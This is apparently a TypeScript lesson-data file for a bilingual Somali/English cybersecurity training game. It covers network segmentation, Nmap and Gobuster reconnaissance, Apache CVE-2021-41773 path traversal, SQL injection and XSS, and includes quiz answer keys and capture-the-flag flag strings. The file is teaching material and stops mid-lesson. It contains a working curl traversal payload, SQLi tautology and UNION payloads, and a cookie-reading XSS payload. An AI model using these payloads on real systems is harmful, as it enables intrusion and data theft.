import { RoomId, RoomTask } from '../types/cyber';

export const ROOM_LESSONS: Record<RoomId, RoomTask[]> = {
  network: [
    {
      id: 'net-task-1',
      taskNumber: 1,
      title: {
        so: 'Fahamka Shabakadda, IP-ga & Aagga DMZ',
        en: 'Network Segmentation & DMZ Architecture',
      },
      summary: {
        so: 'Baro waxa ay tahay kala-qaybinta shabakadda (Network Segmentation), sababta server-rada dibadda loogu rido aagga DMZ (10.10.2.0/24), iyo sida shirkaduhu uga ilaaliyaan kaydka xogta gudaha (Vault) weerarrada tooska ah.',
        en: 'Understand what network segmentation is, why internet-facing servers sit inside a DMZ subnet (10.10.2.0/24), and how organizations protect internal databases in real-world enterprise architecture.',
      },
      diagramType: 'network',
      steps: [
        {
          stepNumber: 1,
          title: {
            so: 'Waa maxay Network Segmentation iyo Aagga DMZ?',
            en: 'What It Is: Subnets, DMZ & Internal Vault Zones',
          },
          body: {
            so: 'Kala-qaybinta shabakadda (Network Segmentation) waa habka shabakad weyn loogu kala jebiyo aagag yaryar (Subnets) si qalab kasta aanu si xor ah ula xiriiri karin qalabka kale. Shirkaduhu waxay geliyaan server-rada dadweynaha u furan (sida bogga shirkadda dmz-portal-01 iyo server-ka faylasha legacy-ftp-02) gudaha aagga DMZ (10.10.2.0/24). Dhanka kale, kaydka xogta xasaasiga ah ee core-vault-db (10.10.8.100) waxaa lagu qariyaa aag gudaha ah oo xaddidan (Internal Vault 10.10.8.0/24).',
            en: 'Network segmentation divides a corporate network into isolated IP subnets so a breach in one zone cannot immediately reach everything else. Public-facing hosts such as dmz-portal-01 and legacy-ftp-02 reside inside the Demilitarized Zone (DMZ, 10.10.2.0/24), while sensitive PostgreSQL records on core-vault-db (10.10.8.100) stay locked inside the Internal Vault subnet (10.10.8.0/24).',
          },
        },
        {
          stepNumber: 2,
          title: {
            so: 'Sababta ay u Dhacdo Halista & Sida Weeraryahanku u Faa’iidaysto',
            en: 'Why It Happens: Flat Network Failures & Lateral Movement',
          },
          body: {
            so: 'Haddii shirkaddu lahayn kala-qaybin (Flat Network), weeraryahan jabsada hal web server oo ku yaalla internet-ka wuxuu isla markiiba si toos ah ula xiriiri karaa kaydka xogta macaamiisha iyo password-yada. Xitaa marka DMZ jiro, haddii xeerarka gateway-ga (edge-fw-01 ee 10.10.1.1) ay noqdaan kuwo dabacsan oo u oggolaada DMZ-ga inuu la hadlo port kasta oo gudaha ah, weeraryahanku wuxuu adeegsadaa "Pivoting" si uu uga gudbo aagga DMZ una galo Vault-ka.',
            en: 'In a flat network without segmentation, compromising one public web application gives an attacker immediate Layer-3 reachability to payroll databases and domain controllers. Even with a DMZ present, overly permissive rules on edge-fw-01 (10.10.1.1) allow compromised DMZ machines to pivot laterally into the Internal Vault.',
          },
        },
        {
          stepNumber: 3,
          title: {
            so: 'Sida Dhabta ah ee Loo Difaaco (Real-Life Defense)',
            en: 'How to Defend: Zero-Trust Firewall Policies & Least Privilege',
          },
          body: {
            so: 'Nolosha dhabta ah, injineerada amnigu waxay ku dhaqmaan xeerka "Default Deny" iyagoo adeegsanaya edge-fw-01: DMZ-gu wuxuu kaliya ku xiriiri karaa Internal API-ga iyadoo la marayo hal port oo la oggol yahay (sida 443/TCP ama 5432/TCP oo u gaar ah API-ga), halka mashiinnada dibadda (192.168.50.8) aan marna loo oggolayn inay toos u gaaraan 10.10.8.0/24. Intaa waxaa dheer, xog kasta oo u dhexaysa aagagga waa in lagu dabagalaa SIEM.',
            en: 'In production, network engineers enforce a strict Default-Deny policy on edge-fw-01: external hosts (192.168.50.8) can only reach explicit DMZ ports (80/443), DMZ hosts may only invoke a narrow internal API port, and direct access from DMZ or Internet to 10.10.8.0/24 is explicitly dropped and logged.',
          },
        },
      ],
      comparisonTable: {
        headers: [
          { so: 'Aagga Shabakadda', en: 'Network Zone' },
          { so: 'Shaqada & Heerka Amniga', en: 'Purpose & Security Exposure' },
        ],
        rows: [
          {
            label: { so: 'External Range', en: 'External Range' },
            description: {
              so: '192.168.50.8 — Mashiinkaaga Kali Linux ee aad ka soo bilaabayso baaritaanka dibadda.',
              en: '192.168.50.8 — Your external Kali operator workstation used for authorized reconnaissance.',
            },
          },
          {
            label: { so: 'DMZ (10.10.2.0/24)', en: 'DMZ (10.10.2.0/24)' },
            description: {
              so: 'Aag u dhexeeya internet-ka iyo gudaha shirkadda (dmz-portal-01 iyo legacy-ftp-02).',
              en: 'Buffer zone hosting public services (dmz-portal-01 and legacy-ftp-02).',
            },
          },
          {
            label: { so: 'Internal Vault', en: 'Internal Vault' },
            description: {
              so: '10.10.8.100 (core-vault-db) — Kaydka xogta shirkadda oo ka xiran gelitaanka tooska ah ee dibadda.',
              en: '10.10.8.100 (core-vault-db) — Restricted core PostgreSQL vault unreachable from external networks.',
            },
          },
        ],
      },
      questions: [
        {
          id: 'q-net-1',
          prompt: {
            so: 'Waa maxay subnet-ka aagga DMZ ee lagu sheegay Tallaabada 1?',
            en: 'What is the CIDR subnet range of the DMZ zone?',
          },
          placeholder: { so: '__.__._._/__', en: '__.__._._/__' },
          acceptedAnswers: ['10.10.2.0/24'],
          hint: {
            so: 'Eeg jadwalka sare qaybta DMZ: 10.10.x.0/24.',
            en: 'Look at the DMZ row in the table above: 10.10.x.0/24.',
          },
          xpReward: 15,
        },
        {
          id: 'q-net-1b',
          prompt: {
            so: 'Waa maxay magaca mashiinka keydka xogta (Internal Vault) ee ku yaalla 10.10.8.100?',
            en: 'What is the hostname of the Perimeter Firewall Gateway at 10.10.1.1?',
          },
          placeholder: {
            so: '____-_____-__',
            en: '____-__-__',
          },
          acceptedAnswers: ['core-vault-db', 'edge-fw-01'],
          hint: {
            so: 'Fiiri Tallaabada 2: edge-fw-__ (ama core-vault-db Af-Soomaaliga).',
            en: 'Check Step 2: edge-fw-__.',
          },
          xpReward: 15,
        },
      ],
    },
    {
      id: 'net-task-2',
      taskNumber: 2,
      title: {
        so: 'Sawiridda Port-yada iyo Adeegyada (Nmap & Gobuster)',
        en: 'Port Discovery & Service Enumeration (Nmap & Gobuster)',
      },
      summary: {
        so: 'Baro sida Nmap u sawiro port-yada TCP/UDP ee furan, sababta noocyada software-ka duqoobay u keenaan halis CVE, iyo sida Gobuster u helo waddooyinka qarsoon ee web-ka.',
        en: 'Learn what Nmap port scanning and Gobuster directory enumeration are, why banner exposure leads to CVE discovery, and how defenders reduce their external attack surface.',
      },
      diagramType: 'network',
      steps: [
        {
          stepNumber: 1,
          title: {
            so: 'Waa maxay Network Scanning & Service Fingerprinting (Nmap -sV)?',
            en: 'What It Is: Active Port & Service Discovery (Nmap -sV)',
          },
          body: {
            so: 'Network Scanning waa habka lagu ogaado mashiinnada nool iyo adeegyada ka furan shabakadda. Markii aad oroddo amarka "nmap -sV 10.10.2.0/24", Nmap wuxuu xirmooyin TCP SYN ah u diraa port-yada server-ka si uu u arko kuwa furan (Open), kadibna calanka -sV wuxuu akhriyaa jawaabta banner-ka si uu u ogaado nooca saxda ah ee software-ka, sida Apache httpd 2.4.49 ama vsftpd 2.3.4.',
            en: 'Network scanning maps live hosts and listening TCP/UDP services across a subnet. Running "nmap -sV 10.10.2.0/24" sends SYN probes to identify open ports and then performs service banner grabbing (-sV) to report exact software versions such as Apache httpd 2.4.49 or vsftpd 2.3.4.',
          },
          codeSnippet: 'nmap -sV 10.10.2.0/24',
        },
        {
          stepNumber: 2,
          title: {
            so: 'Sababta ay u Dhacdo: Galalka Qarsoon & Banner Leaks (Gobuster)',
            en: 'Why It Happens: Hidden Endpoints & Directory Brute-Forcing (Gobuster)',
          },
          body: {
            so: 'Maamulayaasha IT-gu waxay mararka qaar ka tagaan galal muhiim ah oo aan link-goodu ku jirin bogga hore (sida /admin-backup ama /cgi-bin/), iyagoo u malaynaya in aan la arki karin ("Security through obscurity"). Qalabka Gobuster wuxuu si degdeg ah u diraa kumanaan codsi HTTP ah isagoo adeegsanaya liis ereyo ah (Wordlist) si uu u helo waddo kasta oo soo celisa Status 200 ama 403.',
            en: 'Developers frequently leave sensitive endpoints (/cgi-bin/, /admin-backup, /.env) unlinked from the homepage, assuming nobody will guess them ("security through obscurity"). Tools like Gobuster send thousands of automated HTTP requests from a wordlist to uncover hidden paths returning 200 OK, 301 Redirect, or 403 Forbidden.',
          },
          codeSnippet: 'gobuster dir -u http://10.10.2.14',
        },
        {
          stepNumber: 3,
          title: {
            so: 'Sida Dhabta ah ee Loo Difaaco (Attack Surface Reduction)',
            en: 'How to Defend: Minimize Exposure, Rate-Limit & Patch Banners',
          },
          body: {
            so: 'Si looga hortago reconnaissance-ka weeraryahanka: (1) Xir dhammaan port-yada aan loo baahnayn adigoo adeegsanaya Firewall. (2) Ka saar galalka tijaabada iyo backup-yada server-ka web-ka. (3) Xaddid tirada codsiyada (Rate Limiting / WAF) ee hal IP ka iman kara si loo joojiyo Gobuster, isla markaana ku qari nooca software-ka HTTP headers (ServerTokens Prod).',
            en: 'Defenders shrink the attack surface by: (1) closing unused ports at the firewall so Nmap sees minimal exposure, (2) removing backup archives and legacy /cgi-bin directories from production web roots, (3) deploying WAF rate-limiting against Gobuster floods, and (4) suppressing verbose server version headers (ServerTokens Prod).',
          },
        },
      ],
      comparisonTable: {
        headers: [
          { so: 'Amarka Linux', en: 'CLI Command' },
          { so: 'Waxqabadka & Ujeeddada', en: 'Purpose & Output' },
        ],
        rows: [
          {
            label: { so: 'nmap -sV', en: 'nmap -sV' },
            description: {
              so: 'Wuxuu baaraa port-yada furan iyo nooca software-ka si loogu xiro daldaloolada CVE.',
              en: 'Detects open ports and running service versions for CVE matching.',
            },
          },
          {
            label: { so: 'gobuster dir', en: 'gobuster dir' },
            description: {
              so: 'Wuxuu ogaadaa waddooyinka qarsoon ee web-ka (sida /cgi-bin/ ama /admin-backup).',
              en: 'Enumerates hidden web directories and endpoints on HTTP servers.',
            },
          },
          {
            label: { so: 'ls / cat', en: 'ls / cat' },
            description: {
              so: 'Wuxuu taxaa faylasha galkaaga wuxuuna akhriyaa waxa ku qoran gudaha (tusaale flag.txt).',
              en: 'Lists directory files and prints file contents such as notes.txt or flag.txt.',
            },
          },
        ],
      },
      questions: [
        {
          id: 'q-net-2',
          prompt: {
            so: 'Waa maxay flag-ga Nmap ee loo isticmaalo ogaanshaha nooca adeegga (Service Version)?',
            en: 'Which Nmap flag probes open ports to detect exact service versions?',
          },
          placeholder: { so: '___', en: '___' },
          acceptedAnswers: ['-sv', 'sv'],
          hint: {
            so: 'Fiiri Tallaabada 1: nmap ___ 10.10.2.0/24.',
            en: 'Check Step 1: nmap ___ 10.10.2.0/24.',
          },
          xpReward: 15,
        },
        {
          id: 'q-net-2b',
          prompt: {
            so: 'Qalabkee ayaad u adeegsataa helitaanka waddooyinka qarsoon ee web-ka sida /cgi-bin/?',
            en: 'Which tool is used to brute-force hidden directories on a web server?',
          },
          placeholder: { so: '________', en: '________' },
          acceptedAnswers: ['gobuster'],
          hint: {
            so: 'Eeg Tallaabada 2 ama jadwalka sare.',
            en: 'Read Step 2 or the command table above.',
          },
          xpReward: 15,
        },
      ],
    },
    {
      id: 'net-task-3',
      taskNumber: 3,
      title: {
        so: 'Adeegyada Cleartext (FTP/Telnet) & Path Traversal',
        en: 'Cleartext Protocols & Apache Path Traversal (CVE-2021-41773)',
      },
      summary: {
        so: 'Faham sababta adeegyada sir la’aanta ah (FTP Port 21 & Telnet Port 23) iyo Apache 2.4.49 ay u daadiyaan sirta shirkadda, iyo sida Blue Team-ku u xiraan.',
        en: 'Understand what cleartext protocols and Apache path traversal are, why they leak sensitive credentials and server files, and how Blue Teams remediate them.',
      },
      diagramType: 'network',
      steps: [
        {
          stepNumber: 1,
          title: {
            so: 'Waa maxay Adeegyada Cleartext (Port 21 FTP & Port 23 Telnet)?',
            en: 'What It Is: Unencrypted Cleartext Services (FTP & Telnet)',
          },
          body: {
            so: 'FTP (Port 21) iyo Telnet (Port 23) waa adeegyo qadiimi ah oo xogta iyo password-yada ku dira qoraal cad (Cleartext) iyagoon adeegsan wax encryption ah. Haddii qof ku xiran shabakadda uu dhegeysto xirmooyinka (Packet Sniffing), wuxuu si toos ah u akhriyaa username-ka iyo password-ka. Intaa waxaa dheer, "Anonymous FTP" wuxuu qof kasta u furaa gelitaanka faylasha password la’aan.',
            en: 'FTP (Port 21) and Telnet (Port 23) are legacy protocols that transmit commands, usernames, passwords, and files in unencrypted plaintext. Any eavesdropper capturing packets on the wire reads credentials directly. Worse, Anonymous FTP allows unauthenticated users to download internal staging archives.',
          },
        },
        {
          stepNumber: 2,
          title: {
            so: 'Sababta & Sida Weerarku u Dhaco: Apache Path Traversal (CVE-2021-41773)',
            en: 'Why It Happens: Path Normalization Bug in Apache 2.4.49',
          },
          body: {
            so: 'Apache HTTP Server 2.4.49 wuxuu lahaa cilad xagga hubinta waddooyinka faylasha ah (Path Normalization). Haddii weeraryahan u diro codsi URL ah oo adeegsanaya xarafka qarsoon ee ".%2e" (oo u dhigma ".."), server-ku wuxuu ku guuldarraystaa inuu xaddido galka web-ka (/var/www/html), taasoo u oggolaanaysa in la akhriyo faylasha sirta ah ee nidaamka sida /etc/app/flag.txt.',
            en: 'Apache httpd 2.4.49 introduced a path normalization flaw (CVE-2021-41773). When an attacker encodes directory traversal dots as ".%2e" inside a /cgi-bin/ request, Apache decodes the sequence after its security check, letting the attacker escape the web root and read arbitrary files like /etc/app/flag.txt.',
          },
          codeSnippet: 'curl http://10.10.2.14/cgi-bin/.%2e/etc/app/flag.txt',
        },
        {
          stepNumber: 3,
          title: {
            so: 'Sida Dhabta ah ee Loo Difaaco: Hardening & Patch Management',
            en: 'How to Defend: Replace Cleartext Protocols & Patch Promptly',
          },
          body: {
            so: 'Difaaca dhabta ahi wuxuu leeyahay laba tallaabo oo khasab ah: (1) Xir Port 21 iyo Port 23 isla markiiba, kuna beddel SSH (Port 22 oo adeegsada Public Key Auth) iyo SFTP si xog kasta loo siro. (2) Ku hay barnaamijyada server-ka kuwo cusub adigoo u cusbooneysiinaya Apache nuqulka 2.4.62 (ama wixii ka dambeeya 2.4.51) una shidayaa xeerarka ogolaanshaha galka ee adag.',
            en: 'Real-world remediation requires: (1) immediately disabling Telnet (23) and plain/anonymous FTP (21), replacing them with key-authenticated SSH (22) and SFTP; and (2) maintaining an active vulnerability patching cadence—upgrading Apache 2.4.49 to patched 2.4.62+ and restricting directory traversal permissions.',
          },
        },
      ],
      comparisonTable: {
        headers: [
          { so: 'Adeegga & Port-ka', en: 'Service & Port' },
          { so: 'Dhibaatada & Xalka Blue Team', en: 'Vulnerability & Defense' },
        ],
        rows: [
          {
            label: { so: '21/TCP · FTP', en: '21/TCP · FTP' },
            description: {
              so: 'Gelitaan Anonymous ah & sir la’aan — ku xir amarka close-port una beddel SFTP.',
              en: 'Plaintext & anonymous access — disable Port 21 and migrate to SFTP.',
            },
          },
          {
            label: { so: '23/TCP · Telnet', en: '23/TCP · Telnet' },
            description: {
              so: 'Sir ma laha; password-ku wuu muuqdaa — xir Port 23 oo adeegso SSH (Port 22).',
              en: 'Unencrypted remote shell — close Port 23 and enforce key-based SSH.',
            },
          },
          {
            label: { so: '80/TCP · Apache 2.4.49', en: '80/TCP · Apache 2.4.49' },
            description: {
              so: 'CVE-2021-41773 Path Traversal — ku hagaaji nuqulka Apache 2.4.62.',
              en: 'CVE-2021-41773 Path Traversal — apply vendor patch Apache 2.4.62.',
            },
          },
        ],
      },
      questions: [
        {
          id: 'q-net-3',
          prompt: {
            so: 'Waa maxay lambarka TCP port-ka ee adeegga Telnet ee sirta lahayn?',
            en: 'Which TCP port number runs the unencrypted Telnet service?',
          },
          placeholder: { so: '__', en: '__' },
          acceptedAnswers: ['23', 'port 23'],
          hint: {
            so: 'Eeg jadwalka sare safka labaad: __/TCP · Telnet.',
            en: 'Look at row 2 of the table above: __/TCP · Telnet.',
          },
          xpReward: 15,
        },
      ],
    },
    {
      id: 'net-task-4',
      taskNumber: 4,
      title: {
        so: 'Layliga Terminal-ka & Gudbinta Calanka',
        en: 'Terminal Exploitation, Hardening & Flag Capture',
      },
      summary: {
        so: 'Isticmaal terminal-ka dhinaca midig ku yaalla si aad u baarto shabakadda DMZ, u soo saarto calanka GAASHAAN{...}, kadibna u adkayso mashiinnada jilicsan.',
        en: 'Use the dark interactive Kali Linux terminal on the right to enumerate the DMZ subnet, extract the GAASHAAN{...} flag, harden vulnerable services, and verify below.',
      },
      diagramType: 'network',
      steps: [
        {
          stepNumber: 1,
          title: {
            so: 'Baaritaanka Gudaha & Helitaanka Calanka (Red Team)',
            en: 'Step 1 — Enumerate Local Files & DMZ Hosts',
          },
          body: {
            so: 'Ku qor terminal-ka midig: "ls" iyo "cat flag.txt" si aad u akhrido faylka maxalliga ah, ama ku orod "nmap -sV 10.10.2.0/24" iyo "gobuster dir -u http://10.10.2.14" si aad u ogaato daldaloolada DMZ.',
            en: 'Inside the Kali terminal on the right, run "ls" and "cat flag.txt" to inspect local files, then execute "nmap -sV 10.10.2.0/24" and "gobuster dir -u http://10.10.2.14" to map exposed DMZ services.',
          },
          codeSnippet: 'ls && cat flag.txt',
        },
        {
          stepNumber: 2,
          title: {
            so: 'Tijaabinta Path Traversal & FTP (Verification)',
            en: 'Step 2 — Verify Path Traversal & Anonymous FTP',
          },
          body: {
            so: 'Tijaabi in daldaloolku dhab yahay adigoo adeegsanaya "curl http://10.10.2.14/cgi-bin/.%2e/etc/app/flag.txt" ama ku xir "ftp 10.10.2.19" si aad u aragto xogta ku jirta.',
            en: 'Confirm exploitability using "curl http://10.10.2.14/cgi-bin/.%2e/etc/app/flag.txt" or inspect exposed staging backups via "ftp 10.10.2.19".',
          },
          codeSnippet: 'curl http://10.10.2.14/cgi-bin/.%2e/etc/app/flag.txt',
        },
        {
          stepNumber: 3,
          title: {
            so: 'Adkaynta Nidaamka (Blue Team Remediation)',
            en: 'Step 3 — Close Legacy Ports & Patch Apache',
          },
          body: {
            so: 'Marka aad hesho calanka, guji mashiinka legacy-ftp-02 ee khariidadda si aad u xirto Port 21 iyo Port 23, kadibna guji dmz-portal-01 oo dhagsii "Upgrade Apache 2.4.62" si aad u dhammaystirto difaaca.',
            en: 'After extracting the flag, select legacy-ftp-02 on the topology map to close Ports 21 & 23, then select dmz-portal-01 and apply the Apache 2.4.62 security patch.',
          },
        },
      ],
      questions: [
        {
          id: 'q-net-flag',
          prompt: {
            so: 'Waa maxay calanka GAASHAAN{...} ee aad ka heshay terminal-ka Linux ama curl path traversal?',
            en: 'What is the GAASHAAN{...} flag uncovered in the Kali terminal or DMZ web server?',
          },
          placeholder: {
            so: 'GAASHAAN{______________________}',
            en: 'GAASHAAN{______________________}',
          },
          acceptedAnswers: [
            'GAASHAAN{l1nux_r3c0n_m4st3r_2026}',
            'GAASHAAN{p4th_tr4v3rs4l_d1sc0v3r3d_2026}',
            'GAASHAAN{ftp_4n0nym0us_l34k_x92}',
          ],
          hint: {
            so: 'Ku qor "cat flag.txt" terminal-ka midig ku yaalla dhexdiisa.',
            en: 'Run "cat flag.txt" inside the Kali Linux terminal on the right.',
          },
          xpReward: 100,
          isFlagQuestion: true,
        },
      ],
      includesFlagBox: true,
    },
  ],

  webapp: [
    {
      id: 'web-task-1',
      taskNumber: 1,
      title: {
        so: 'Sida SQL Injection u Jebiyo Koodka Database-ka',
        en: 'Understanding SQL Injection & String Concatenation',
      },
      summary: {
        so: 'Baro waxa uu yahay SQL Injection (SQLi), sababta isku-darka qoraalka (String Concatenation) uu u keeno in amarka database-ka la afduubo, iyo sida weeraryahanku u soo saaro xogta sirta ah.',
        en: 'Learn what SQL Injection is, why unsafe string concatenation lets user input rewrite SQL queries, and how attackers bypass authentication and dump sensitive database tables.',
      },
      diagramType: 'sqli',
      steps: [
        {
          stepNumber: 1,
          title: {
            so: 'Waa maxay SQL Injection (SQLi)?',
            en: 'What It Is: Code Injection Against Database Queries',
          },
          body: {
            so: 'SQL Injection waa daldalool amni oo web-ka ku dhaca marka xogta uu soo geliyo isticmaaluhu ay si toos ah u beddesho qaab-dhismeedka amarka SQL ee database-ka loo dirayo. Halkii magaca shaqaalaha loo akhrin lahaa qoraal raadin caadi ah, database-ku wuxuu u fahmaa inuu yahay amar cusub oo u fasaxaya soo saaridda xogta shirkadda.',
            en: 'SQL Injection occurs when untrusted user input is interpreted as executable SQL commands rather than harmless literal data. Instead of searching for a single username, the database executes injected SQL operators that reveal restricted columns or bypass login checks.',
          },
        },
        {
          stepNumber: 2,
          title: {
            so: 'Sababta & Sida uu u Dhaco: String Concatenation & Tautology',
            en: 'Why It Happens: Single-Quote Breakout & Always-True Logic',
          },
          body: {
            so: 'Dhibaatadu waxay timaaddaa marka developer-ku ku dhiso amarka SQL isku-darka qoraalka sida: "WHERE username = \'" + input + "\'". Haddii weeraryahanku qoro \' OR \'1\'=\'1, calaamadda hore (\') waxay xirtaa qoraalkii hore, OR \'1\'=\'1\' waxay noqotaa xaalad mar walba RUN ah (TRUE), database-kuna wuxuu soo daabacaa dhammaan shaqaalaha iyo sirta ku qoran.',
            en: 'The root cause is building SQL strings via concatenation ("WHERE username = \'" + input + "\'"). Typing \' OR \'1\'=\'1 closes the string literal with the single quote (\') and appends a boolean tautology (\'1\'=\'1\' is always TRUE), forcing the WHERE clause to match and dump every row in the employees table.',
          },
          codeSnippet: "SELECT * FROM employees WHERE username = '' OR '1'='1';",
        },
        {
          stepNumber: 3,
          title: {
            so: 'Sida Dhabta ah ee Loo Difaaco: Input Validation & Least Privilege',
            en: 'How to Defend: Query Binding & Database Account Isolation',
          },
          body: {
            so: 'Nolosha dhabta ah, difaaca koowaad waa joojinta String Concatenation iyo isticmaalka Parameterized Queries (Prepared Statements). Waxaa intaa dheer: (1) Adeegso Database User leh awood xaddidan (Least Privilege — tusaale web app-ku yaanuu lahayn DROP TABLE ama ADMIN). (2) Xaddid tiirarka la soo celinayo (yaan la qorin SELECT *). (3) Ku dar Web Application Firewall (WAF) si loo ogaado isku-dayada SQLi.',
            en: 'In production engineering: (1) replace all concatenated queries with Parameterized Queries, (2) enforce Least Privilege on database accounts so the web tier cannot read system tables or drop schemas, (3) avoid wildcard "SELECT *" projections that leak secret columns, and (4) log anomalous SQL errors in your SIEM without exposing stack traces to users.',
          },
        },
      ],
      comparisonTable: {
        headers: [
          { so: 'SQL Payload', en: 'SQL Payload' },
          { so: 'Saamaynta Query-ga', en: 'Effect on Backend Database' },
        ],
        rows: [
          {
            label: { so: 'amina.hassan', en: 'amina.hassan' },
            description: {
              so: 'Raadin caadi ah oo soo celisa hal saf oo keliya.',
              en: 'Normal lookup returning only one matching employee row.',
            },
          },
          {
            label: { so: "' OR '1'='1", en: "' OR '1'='1" },
            description: {
              so: 'Jebin Boolean ah oo soo saarta dhammaan diiwaannada miiska.',
              en: 'Boolean tautology dumping every row in the employees table.',
            },
          },
          {
            label: { so: "' UNION SELECT ...", en: "' UNION SELECT ..." },
            description: {
              so: 'Isku-daridda natiijada miis kale si loo soo saaro xog qarsoon.',
              en: 'Appends results from additional tables into the active response.',
            },
          },
        ],
      },
      questions: [
        {
          id: 'q-web-1',
          prompt: {
            so: 'Xarafkee / calaamadee ayaad ku jebisaa qoraalka SQL si aad u bilowdo payload-ka injection-ka?',
            en: 'Which punctuation character breaks out of the SQL string literal in `' + " OR '1'='1" + '`?',
          },
          placeholder: { so: '______ _____', en: '______ _____' },
          acceptedAnswers: ["'", 'single quote', 'quote'],
          hint: {
            so: 'Fiiri Tallaabada 2: calaamadda ( \' ) waxaa loo yaqaan single quote.',
            en: 'Check Step 2: it is called a single quote (\').',
          },
          xpReward: 15,
        },
      ],
    },
    {
      id: 'web-task-2',
      taskNumber: 2,
      title: {
        so: 'Hagaajinta SQLi: Parameterized Queries ($1)',
        en: 'Defending Against SQLi with Parameterized Queries',
      },
      summary: {
        so: 'Faham qaabka shaqo ee Parameterized Queries (Prepared Statements), sababta ay u kala saaraan amarka SQL iyo xogta, iyo sida ORM-yada casriga ahi u joojiyaan SQLi.',
        en: 'Understand how Parameterized Queries (Prepared Statements) work inside the database engine, why blacklists fail, and how proper binding completely neutralizes SQL Injection.',
      },
      diagramType: 'sqli',
      steps: [
        {
          stepNumber: 1,
          title: {
            so: 'Waa maxay Parameterized Query ($1)?',
            en: 'What It Is: Separating SQL Code from Bound Values ($1)',
          },
          body: {
            so: 'Parameterized Query (oo sidoo kale loo yaqaan Prepared Statement) waa hab ammaan ah oo database-ka loogu diro qaabka amarka SQL oo leh meel banaan ($1 ama ?), iyadoo xogta isticmaalaha loo diro gaar ahaan. Database-ku marka hore wuu diyaariyaa qaabka amarka, kadibna wuxuu $1 u akhriyaa sidii qoraal caadi ah oo keliya.',
            en: 'A Parameterized Query sends the SQL command template containing placeholders ($1 or ?) separately from the user-supplied value. The database engine compiles the query execution plan first, then safely inserts the bound parameter strictly as a data value—never as executable syntax.',
          },
          codeSnippet: 'db.query("SELECT * FROM employees WHERE username = $1", [input]);',
        },
        {
          stepNumber: 2,
          title: {
            so: 'Sababta ay Filtering-ka Gacanta ah u Fashilmaan',
            en: 'Why It Happens: Why Naive Input Blacklists Fail',
          },
          body: {
            so: 'Barnaamij-sameeyayaasha qaar waxay isku dayaan inay tirtiraan ereyada "OR" ama "--" iyagoo adeegsanaya regex. Hase yeeshee, weeraryahannadu si fudud ayay uga gudbaan (sida oR, /**/, ama hex encoding), halka haddii la beddelo qoraalka magac caadi ah (sida O\'Brien) uu jabo. Sababtaas darteed, kala-saarista xogta iyo koodka ($1) waa xalka keliya ee boqolkiiba boqol sugan.',
            en: 'Developers sometimes attempt regex blacklists to strip keywords like "OR" or "--". Attackers routinely bypass filters via case variation (oR), inline SQL comments (/**/), or alternative encodings, while legitimate names like "O\'Brien" break. Structural separation via placeholders ($1) eliminates the entire vulnerability class.',
          },
        },
        {
          stepNumber: 3,
          title: {
            so: 'Sida Dhabta ah ee Loo Difaaco: ORM & Static Code Analysis',
            en: 'How to Defend: Use Parameterized Drivers & CI/CD SAST Checks',
          },
          body: {
            so: 'Nolosha dhabta ah, marka aad dhisayso Node.js, Python, ama Go backend: (1) Mar walba u gudbi xogta qaab parameter array ah [userInput] ama adeegso ORM sugan sida Drizzle/Prisma. (2) Ku dar qalabka SAST (sida ESLint security rules ama Semgrep) gudaha GitHub Actions si loo diido kood kasta oo isku dara template strings gudaha db.query().',
            en: 'In real software teams: (1) always pass user values as parameter arrays ([userInput]) or use type-safe ORMs like Drizzle/Prisma without raw interpolation, and (2) enable automated SAST scanners (Semgrep, CodeQL) in CI/CD pipelines to block unsafe template literals inside database calls before deployment.',
          },
        },
      ],
      comparisonTable: {
        headers: [
          { so: 'Habka Koodka', en: 'Implementation Pattern' },
          { so: 'Heerka Amniga', en: 'Security Verdict' },
        ],
        rows: [
          {
            label: { so: 'String Concatenation', en: 'String Concatenation' },
            description: {
              so: 'HALIS: Xogta isticmaaluhu waxay beddeli kartaa amarka SQL.',
              en: 'VULNERABLE: User input can alter SQL execution logic.',
            },
          },
          {
            label: { so: 'Parameterized ($1)', en: 'Parameterized ($1)' },
            description: {
              so: 'AMMAAN: Xogta waxaa loo akhriyaa qoraal ahaan oo keliya ($1).',
              en: 'SECURE: Input is strictly bound as data and never parsed as SQL.',
            },
          },
        ],
      },
      questions: [
        {
          id: 'q-web-2',
          prompt: {
            so: 'Waa maxay habka ammaanka ah ee kala saara koodka SQL iyo xogta isticmaalaha ($1)?',
            en: 'What secure coding pattern separates SQL syntax from bound user input ($1)?',
          },
          placeholder: {
            so: '_____________ _______',
            en: '_____________ _______',
          },
          acceptedAnswers: [
            'parameterized query',
            'parameterized queries',
            'prepared statement',
            'prepared statements',
            'parameterized',
          ],
          hint: {
            so: 'Fiiri cinwaanka Task 2: _____________ Queries.',
            en: 'Check the Task 2 title: _____________ Queries.',
          },
          xpReward: 15,
        },
      ],
    },
    {
      id: 'web-task-3',
      taskNumber: 3,
      title: {
        so: 'Cross-Site Scripting (XSS) & HTML Encoding',
        en: 'Cross-Site Scripting (XSS) & Safe Output Encoding',
      },
      summary: {
        so: 'Baro waxa uu yahay Cross-Site Scripting (XSS), sababta innerHTML uu u fuliyo JavaScript khatar ah, iyo sida textContent iyo Content Security Policy u ilaaliyaan isticmaalayaasha.',
        en: 'Learn what Cross-Site Scripting (XSS) is, why unsafe innerHTML DOM sinks steal sessions, and how HTML output encoding plus CSP stop script execution in real applications.',
      },
      diagramType: 'xss',
      steps: [
        {
          stepNumber: 1,
          title: {
            so: 'Waa maxay Cross-Site Scripting (XSS)?',
            en: 'What It Is: Client-Side Script Injection in Browsers',
          },
          body: {
            so: 'Cross-Site Scripting (XSS) waa weerar uu qofka xumi kood JavaScript ah ku dhex qoro bog web ah (sida fariin support ticket ah), kadibna browser-ka dhibbanaha uu u qaato in koodkaasi ka yimid shirkadda lafteeda. Tani waxay u ogolaanaysaa weeraryahanka inuu xado session cookies ama u diro ficillo isagoo isticmaalaya akoonka dhibbanaha.',
            en: 'Cross-Site Scripting (XSS) occurs when an attacker injects malicious JavaScript into a trusted web page (such as a support ticket or search bar). The victim’s browser blindly executes the script under the website’s origin, letting the attacker steal session tokens or perform unauthorized actions.',
          },
        },
        {
          stepNumber: 2,
          title: {
            so: 'Sababta uu u Dhaco: Qatarta innerHTML & DOM Sinks',
            en: 'Why It Happens: Unsanitized innerHTML & Event Handlers',
          },
          body: {
            so: 'Marka developer-ku qoro "ticketNode.innerHTML = userInput", browser-ku wuxuu qoraalkaas u fasiraa sidii HTML dhab ah. Haddii weeraryahan soo diro <img src=x onerror=alert(document.cookie)>, browser-ku sawirka wuu waayaa kadibna wuxuu isla markiiba fuliyaa koodka JavaScript ee ku jira onerror.',
